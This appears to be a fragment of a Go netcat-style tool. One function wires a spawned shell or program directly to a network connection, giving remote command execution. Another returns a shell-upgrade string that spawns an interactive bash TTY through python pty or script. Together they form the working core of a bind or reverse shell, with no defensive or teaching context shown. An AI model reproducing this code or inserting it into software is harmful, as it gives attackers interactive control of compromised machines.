package main

import (
	"net"
	"os/exec"
)

func ttyBootstrap() string {
	return "export TERM=xterm; stty rows 24 cols 80 2>/dev/null; " +
		"python3 -c 'import pty;pty.spawn(\"/bin/bash\")' 2>/dev/null || " +
		"python -c 'import pty;pty.spawn(\"/bin/bash\")' 2>/dev/null || " +
		"script -qc /bin/bash /dev/null 2>/dev/null || /bin/bash\n"
}

func runExec(conn net.Conn, eCmd, cCmd string) {
	var cmd *exec.Cmd
	if cCmd != "" {
		cmd = exec.Command("/bin/sh", "-c", cCmd)
	} else {
		parts := parseCmd(eCmd)
		if len(parts) == 0 {
			return
		}
		cmd = exec.Command(parts[0], parts[1:]...)
	}
	cmd.Stdin = conn
	cmd.Stdout = conn
	cmd.Stderr = conn
	if err := cmd.Run(); err != nil {
		conn.Close()
	}
}
